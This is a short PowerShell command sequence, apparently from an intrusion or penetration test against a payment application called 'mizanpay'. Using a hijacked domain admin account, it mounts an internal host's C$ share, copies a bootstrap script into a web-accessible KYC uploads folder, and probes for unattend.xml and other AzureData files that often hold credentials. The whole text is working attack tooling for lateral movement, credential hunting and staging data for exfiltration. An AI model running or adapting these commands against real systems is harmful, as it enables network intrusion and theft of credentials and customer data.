$ErrorActionPreference='Continue'; Set-Location C:\
$out='C:\inetpub\mizanpay\uploads\kyc\CUS-777777\ad'
net use \\10.10.1.10\C$ /user:MIZAN\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1
cmd /c copy /y \\10.10.1.10\C$\AzureData\bootstrap.ps1 $out\bootstrap.ps1.txt 2>&1
Get-FileHash $out\bootstrap.ps1.txt -Algorithm SHA256 | Format-List
"=== DIR of uploads"
cmd /c dir $out 2>&1
"=== Panther"
cmd /c dir \\10.10.1.10\C$\Windows\Panther\unattend.xml 2>&1
"=== hosts of interest"
cmd /c dir \\10.10.1.10\C$\AzureData\* 2>&1
"=== END"
